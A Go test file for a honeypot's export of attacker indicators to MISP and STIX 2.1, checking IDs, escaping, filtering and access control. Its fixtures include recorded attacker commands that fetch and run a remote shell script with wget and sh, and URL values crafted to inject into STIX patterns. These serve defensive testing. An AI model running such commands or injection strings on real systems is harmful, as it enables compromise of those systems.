package main

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strings"
	"testing"
	"time"
)

// Tests zum Export für MISP und STIX 2.1 (export.go).

var (
	stixIndicatorID = regexp.MustCompile(`^indicator--[0-9a-f]{8}-[0-9a-f]{4}-5[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$`)
	anyUUID         = regexp.MustCompile(`^[0-9a-f]{8}-[0-9a-f]{4}-[1-5][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$`)
	stixTSRe        = regexp.MustCompile(`^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}\.\d{3}Z$`)
)

func TestUUIDv5(t *testing.T) {
	// Bekannter Wert (z. B. Python: uuid.uuid5(uuid.NAMESPACE_DNS, "python.org"))
	if got := uuidV5(nsDNS, "python.org"); got != "886313e1-3b8a-5372-9b90-0c9aee199e5d" {
		t.Fatalf("UUIDv5: %s", got)
	}
	if a, b := randUUID(), randUUID(); !anyUUID.MatchString(a) || a == b {
		t.Fatal("zufällige UUID")
	}
}

// stixLiteral liest das erste STIX-Zeichenkettenliteral nach prefix und gibt den Wert und den
// Rest des Musters zurück (Backslash maskiert genau das folgende Zeichen).
func stixLiteral(t *testing.T, pattern, prefix string) (string, string) {
	t.Helper()
	if !strings.HasPrefix(pattern, prefix+"'") {
		t.Fatalf("Muster %q beginnt nicht mit %q", pattern, prefix)
	}
	s := pattern[len(prefix)+1:]
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		switch s[i] {
		case '\\':
			if i+1 >= len(s) || s[i+1] != '\\' && s[i+1] != '\'' {
				t.Fatalf("ungültige Maskierung in %q", pattern)
			}
			i++
			b.WriteByte(s[i])
		case '\'':
			return b.String(), s[i+1:]
		default:
			b.WriteByte(s[i])
		}
	}
	t.Fatalf("Literal nicht geschlossen: %q", pattern)
	return "", ""
}

func exportSample() *exportData {
	now := time.Now().UnixMilli()
	return &exportData{
		Range: "7d", Since: time.Now().Add(-7 * 24 * time.Hour), Until: time.Now(),
		IPs: []expIP{
			{IP: "203.0.113.7", Country: "NL", CountryName: "Niederlande", ASN: 64500, ASOrg: "Beispiel B.V.", First: now - 3600e3, Last: now, Events: 42, Stufe: 3, Services: []string{"ssh", "telnet"}},
			{IP: "2001:db8::1", Country: "DE", First: now - 60e3, Last: now, Events: 3, Stufe: 1, Services: []string{"http"}},
			{IP: "203.0.113.8", First: now, Last: now, Events: 1, Stufe: 0},
		},
		URLs: []expURL{
			{URL: `http://x/'] OR [x='`, First: now - 5e3, Last: now, Uses: 2, NIPs: 1, Services: []string{"ssh"}},
			{URL: `http://x/a\b'c\'`, First: now, Last: now, Uses: 1, NIPs: 1},
		},
		Files: []expFile{
			{SHA256: strings.Repeat("ab", 32), Name: "bot|evil\n.sh", Source: "http://198.51.100.9/bot.sh", First: now, Last: now, Malware: true},
			{SHA256: strings.Repeat("cd", 32), First: now, Last: now},
		},
	}
}

func TestBuildSTIX(t *testing.T) {
	d := exportSample()
	o := exportOpts{Range: "7d", MinStufe: 0, Limit: 100, TLP: "green"}
	in := exportInstance{UUID: "11111111-2222-4333-8444-555555555555", Created: time.Date(2026, 1, 2, 3, 4, 5, 0, time.UTC).UnixMilli()}
	b1 := buildSTIX(d, d.pick(o), o, in)
	raw, err := json.Marshal(b1)
	if err != nil {
		t.Fatal(err)
	}
	var b struct {
		Type    string           `json:"type"`
		ID      string           `json:"id"`
		Objects []map[string]any `json:"objects"`
	}
	if err := json.Unmarshal(raw, &b); err != nil || b.Type != "bundle" || !strings.HasPrefix(b.ID, "bundle--") {
		t.Fatalf("Bundle: %v %s", err, raw)
	}
	var identity string
	var patterns []string
	for _, x := range b.Objects {
		if x["spec_version"] != "2.1" {
			t.Fatalf("spec_version fehlt: %v", x)
		}
		switch x["type"] {
		case "identity":
			identity = x["id"].(string)
		case "marking-definition":
			if x["id"] != "marking-definition--34098fce-860f-48ae-8e50-ebd3cc5e41da" {
				t.Fatalf("TLP: %v", x)
			}
		case "indicator":
			for _, k := range []string{"id", "created", "modified", "pattern", "pattern_type", "valid_from", "created_by_ref"} {
				if _, ok := x[k].(string); !ok {
					t.Fatalf("Pflichtfeld %s fehlt: %v", k, x)
				}
			}
			if !stixIndicatorID.MatchString(x["id"].(string)) || x["pattern_type"] != "stix" || x["created_by_ref"] != identity {
				t.Fatalf("Indikator: %v", x)
			}
			for _, k := range []string{"created", "modified", "valid_from"} {
				if !stixTSRe.MatchString(x[k].(string)) {
					t.Fatalf("Zeit %s: %v", k, x[k])
				}
			}
			if x["modified"].(string) < x["created"].(string) {
				t.Fatalf("modified vor created: %v", x)
			}
			if c, _ := x["confidence"].(float64); c < 1 || c > 100 {
				t.Fatalf("confidence: %v", x)
			}
			patterns = append(patterns, x["pattern"].(string))
		default:
			t.Fatalf("unerwartetes Objekt %v", x)
		}
	}
	if identity == "" || len(patterns) != 7 {
		t.Fatalf("identity %q, %d Muster: %v", identity, len(patterns), patterns)
	}
	if patterns[0] != "[ipv4-addr:value = '203.0.113.7']" || patterns[1] != "[ipv6-addr:value = '2001:db8::1']" {
		t.Fatalf("IP-Muster: %v", patterns[:3])
	}
	// Bösartige Werte: Literal muss genau den Wert enthalten und danach nur "]" folgen
	for i, want := range []string{d.URLs[0].URL, d.URLs[1].URL} {
		got, rest := stixLiteral(t, patterns[3+i], "[url:value = ")
		if got != want || rest != "]" {
			t.Fatalf("Maskierung: %q -> %q, Rest %q (Muster %s)", want, got, rest, patterns[3+i])
		}
	}
	if patterns[3] != `[url:value = 'http://x/\'] OR [x=\'']` {
		t.Fatalf("Muster: %s", patterns[3])
	}
	if patterns[5] != "[file:hashes.'SHA-256' = '"+strings.Repeat("ab", 32)+"']" {
		t.Fatalf("Hash-Muster: %s", patterns[5])
	}
	// Gleiche Instanz und gleicher Wert: gleiche ID; andere Instanz: andere ID
	b2 := buildSTIX(d, d.pick(o), o, in)
	if b2.Objects[2].ID != b1.Objects[2].ID || b2.Objects[0].ID != b1.Objects[0].ID || b2.ID == b1.ID {
		t.Fatal("IDs nicht stabil")
	}
	other := buildSTIX(d, d.pick(o), o, exportInstance{UUID: "99999999-2222-4333-8444-555555555555", Created: in.Created})
	if other.Objects[2].ID == b1.Objects[2].ID {
		t.Fatal("verschiedene Instanzen mit gleicher ID")
	}
	if strings.Contains(string(raw), "\\u003c") || !json.Valid(raw) {
		t.Fatal("JSON")
	}
}

func TestBuildMISP(t *testing.T) {
	d := exportSample()
	o := exportOpts{Range: "7d", MinStufe: 1, Limit: 100, TLP: "amber"}
	raw, err := json.Marshal(buildMISP(d, d.pick(o), o, time.Now()))
	if err != nil {
		t.Fatal(err)
	}
	var m struct {
		Event map[string]any `json:"Event"`
	}
	if err := json.Unmarshal(raw, &m); err != nil || m.Event == nil {
		t.Fatalf("%v %s", err, raw)
	}
	ev := m.Event
	for _, k := range []string{"uuid", "info", "date", "threat_level_id", "analysis", "distribution", "timestamp"} {
		if s, _ := ev[k].(string); s == "" {
			t.Fatalf("Event.%s fehlt: %v", k, ev)
		}
	}
	if !anyUUID.MatchString(ev["uuid"].(string)) || !regexp.MustCompile(`^\d{4}-\d{2}-\d{2}$`).MatchString(ev["date"].(string)) {
		t.Fatalf("Event: %v", ev)
	}
	if !strings.Contains(string(raw), `"name":"tlp:amber"`) {
		t.Fatal("TLP-Tag fehlt")
	}
	attrs, _ := ev["Attribute"].([]any)
	types := map[string][]string{}
	for _, x := range attrs {
		a := x.(map[string]any)
		for _, k := range []string{"uuid", "type", "category", "value", "distribution", "timestamp"} {
			if s, _ := a[k].(string); s == "" {
				t.Fatalf("Attribut.%s fehlt: %v", k, a)
			}
		}
		if _, ok := a["to_ids"].(bool); !ok || !anyUUID.MatchString(a["uuid"].(string)) {
			t.Fatalf("Attribut: %v", a)
		}
		if a["first_seen"].(string) > a["last_seen"].(string) {
			t.Fatalf("first_seen nach last_seen: %v", a)
		}
		types[a["type"].(string)] = append(types[a["type"].(string)], a["value"].(string))
		if a["value"] == "203.0.113.7" {
			c := a["comment"].(string)
			for _, want := range []string{"Land NL (Niederlande)", "AS64500 Beispiel B.V.", "Stufe: Befehle ausgeführt", "Dienste: ssh, telnet", "42 Ereignisse"} {
				if !strings.Contains(c, want) {
					t.Fatalf("Kommentar ohne %q: %s", want, c)
				}
			}
		}
	}
	// Stufe 0 (203.0.113.8) fällt bei „ab Versuche“ weg
	if strings.Join(types["ip-src"], " ") != "203.0.113.7 2001:db8::1" || len(types["url"]) != 2 || len(types["sha256"]) != 2 {
		t.Fatalf("Attribute: %v", types)
	}
	if len(types["filename|sha256"]) != 1 || types["filename|sha256"][0] != "botevil.sh|"+strings.Repeat("ab", 32) {
		t.Fatalf("filename|sha256: %v", types["filename|sha256"])
	}
	if types["url"][0] != `http://x/'] OR [x='` {
		t.Fatalf("Adresse verändert: %q", types["url"][0])
	}
}

func TestExportOptsAndLimits(t *testing.T) {
	get := func(q string) exportOpts {
		return parseExportOpts(httptest.NewRequest("GET", "/api/export/misp?"+q, nil))
	}
	if o := get(""); o.Range != "7d" || o.MinStufe != 1 || o.Limit != exportDefLimit || o.TLP != "green" {
		t.Fatalf("Vorgaben: %+v", o)
	}
	if o := get("range=90d&stufe=9&limit=999999&tlp=red"); o.Range != "30d" || o.Dur != fundeMaxRange || o.MinStufe != 4 || o.Limit != exportMaxLimit || o.TLP != "green" {
		t.Fatalf("Grenzen: %+v", o)
	}
	if o := get("range=1h&stufe=0&limit=-5&tlp=WHITE"); o.Range != "24h" || o.MinStufe != 0 || o.Limit != exportDefLimit || o.TLP != "clear" {
		t.Fatalf("klein: %+v", o)
	}
	if o := get("range=x'y&stufe=-3"); o.Range != "7d" || o.MinStufe != 0 {
		t.Fatalf("ungültig: %+v", o)
	}
	d := exportSample()
	s := d.pick(exportOpts{MinStufe: 0, Limit: 1})
	if len(s.IPs) != 1 || len(s.URLs) != 1 || len(s.Files) != 1 || !s.Cut {
		t.Fatalf("Obergrenze: %+v", s)
	}
	if s := d.pick(exportOpts{MinStufe: 3, Limit: 10}); len(s.IPs) != 1 || s.Cut {
		t.Fatalf("Stufe: %+v", s)
	}
}

func TestExportIPs(t *testing.T) {
	setOwnNets(OwnNets{Private: true})
	list := []*Attack{
		{IP: "203.0.113.1", First: 100, Last: 200, Events: 5, Stufe: 1, Services: []string{"ssh"}, Country: "CN"},
		{IP: "203.0.113.1", First: 50, Last: 300, Events: 7, Stufe: 3, Services: []string{"telnet", "ssh"}, Country: "NL", ASN: 1},
		{IP: "203.0.113.2", First: 10, Last: 20, Events: 100, Stufe: 2},
		{IP: "203.0.113.3", Events: 9, Stufe: 4, Own: true},
		{IP: "203.0.113.4", Events: 9, Stufe: 1, Scanner: "Censys"},                // Forschungsscanner
		{IP: "203.0.113.5", Events: 9, Stufe: 2, Scanner: "Censys", Success: true}, // Ausnahme gilt nicht mehr
		{IP: "203.0.113.6", Events: 9, Stufe: 1, Services: []string{"sip", "dns"}}, // nur UDP: fälschbar
		{IP: "192.168.1.9", Events: 9, Stufe: 4},                                   // privat
		{IP: "203.0.113.7", Events: 9, Stufe: 4, Sensors: []string{"fremd"}},       // per skip
		{IP: "kein-ip", Events: 9, Stufe: 4},
	}
	got := exportIPs(list, func(a *Attack) bool { return contains(a.Sensors, "fremd") })
	var ips []string
	for _, x := range got {
		ips = append(ips, x.IP)
	}
	if strings.Join(ips, " ") != "203.0.113.1 203.0.113.2 203.0.113.5" {
		t.Fatalf("IPs: %v", ips)
	}
	a := got[0]
	if a.First != 50 || a.Last != 300 || a.Events != 12 || a.Stufe != 3 || a.Country != "NL" || strings.Join(a.Services, ",") != "ssh,telnet" {
		t.Fatalf("zusammengefasst: %+v", a)
	}
}

// Ende zu Ende: Anmeldung, Leserolle, Dateiname, Regeln der Weitergabe (eigene Adresse).
func TestExportEndpoints(t *testing.T) {
	allowDoc(t)
	setOwnNets(OwnNets{Private: true})
	h := shareHive(t)
	h.st.lookupPut("self", "internetdb", `{"IP":"198.51.100.99"}`) // eigene öffentliche Adresse
	addEvent(h, "command", "ssh", "203.0.113.50", "", "", map[string]any{"input": "cd /tmp; wget http://198.51.100.20/t.sh; sh t.sh"})
	addEvent(h, "command", "ssh", "203.0.113.51", "", "", map[string]any{"input": "wget http://198.51.100.21/x?ziel=198.51.100.99"}) // enthält die eigene Adresse
	addEvent(h, "command", "ssh", "192.168.1.5", "", "", map[string]any{"input": "wget http://198.51.100.22/own.sh"})                // eigener Test
	addEvent(h, "connect", "ssh", "198.51.100.99", "", "", nil)                                                                      // eigene Adresse
	h.auth = NewAuth(h.st, "tok", false)
	h.auth.EnsureAdmin("admin", "adminpasswort1")
	if err := h.auth.CreateUser("gast", "gastpasswort1", "viewer"); err != nil {
		t.Fatal(err)
	}
	ui, _ := h.routes(false, "", http.NotFoundHandler())
	cookie := func(user string) *http.Cookie {
		rec := httptest.NewRecorder()
		if err := h.auth.startSession(rec, httptest.NewRequest("GET", "/", nil), user); err != nil {
			t.Fatal(err)
		}
		return rec.Result().Cookies()[0]
	}
	call := func(c *http.Cookie, path string) *httptest.ResponseRecorder {
		req := httptest.NewRequest("GET", path, nil)
		if c != nil {
			req.AddCookie(c)
		}
		rec := httptest.NewRecorder()
		ui.ServeHTTP(rec, req)
		return rec
	}
	for _, p := range []string{"/api/export/misp", "/api/export/stix"} {
		if rec := call(nil, p); rec.Code != 401 {
			t.Fatalf("%s ohne Anmeldung: %d", p, rec.Code)
		}
	}
	gast := cookie("gast")
	rec := call(gast, "/api/export/misp?range=24h&stufe=0")
	if rec.Code != 200 {
		t.Fatalf("MISP als Leserolle: %d %s", rec.Code, rec.Body)
	}
	if cd := rec.Header().Get("Content-Disposition"); !strings.HasPrefix(cd, `attachment; filename="hivornet-misp-24h-`) {
		t.Fatalf("Content-Disposition: %s", cd)
	}
	body := rec.Body.String()
	for _, want := range []string{`"value":"203.0.113.50"`, `"value":"203.0.113.51"`, `"value":"http://198.51.100.20/t.sh"`} {
		if !strings.Contains(body, want) {
			t.Fatalf("fehlt %s: %s", want, body)
		}
	}
	for _, bad := range []string{"198.51.100.99", "192.168.1.5", "own.sh"} {
		if strings.Contains(body, bad) {
			t.Fatalf("enthält %s: %s", bad, body)
		}
	}
	rec = call(cookie("admin"), "/api/export/stix?range=7d&stufe=0&limit=1")
	if rec.Code != 200 || !strings.HasPrefix(rec.Header().Get("Content-Disposition"), `attachment; filename="hivornet-stix-7d-`) {
		t.Fatalf("STIX: %d %v", rec.Code, rec.Header())
	}
	var b stixBundle
	if err := json.Unmarshal(rec.Body.Bytes(), &b); err != nil || b.Type != "bundle" {
		t.Fatalf("%v %s", err, rec.Body)
	}
	n := 0
	for _, o := range b.Objects {
		if o.Type == "indicator" {
			n++
		}
	}
	if n != 2 || !strings.Contains(rec.Header().Get("X-Hivornet-Export"), "cut=true") { // je eine IP und eine Adresse
		t.Fatalf("Obergrenze: %d Indikatoren, %s", n, rec.Header().Get("X-Hivornet-Export"))
	}
	// Zweiter Abruf: gleiche Kennung der Instanz, gleiche IDs
	rec2 := call(cookie("admin"), "/api/export/stix?range=7d&stufe=0&limit=1")
	var b2 stixBundle
	json.Unmarshal(rec2.Body.Bytes(), &b2)
	if len(b2.Objects) != len(b.Objects) || b2.Objects[0].ID != b.Objects[0].ID || b2.Objects[2].ID != b.Objects[2].ID {
		t.Fatal("IDs beim zweiten Export anders")
	}
}
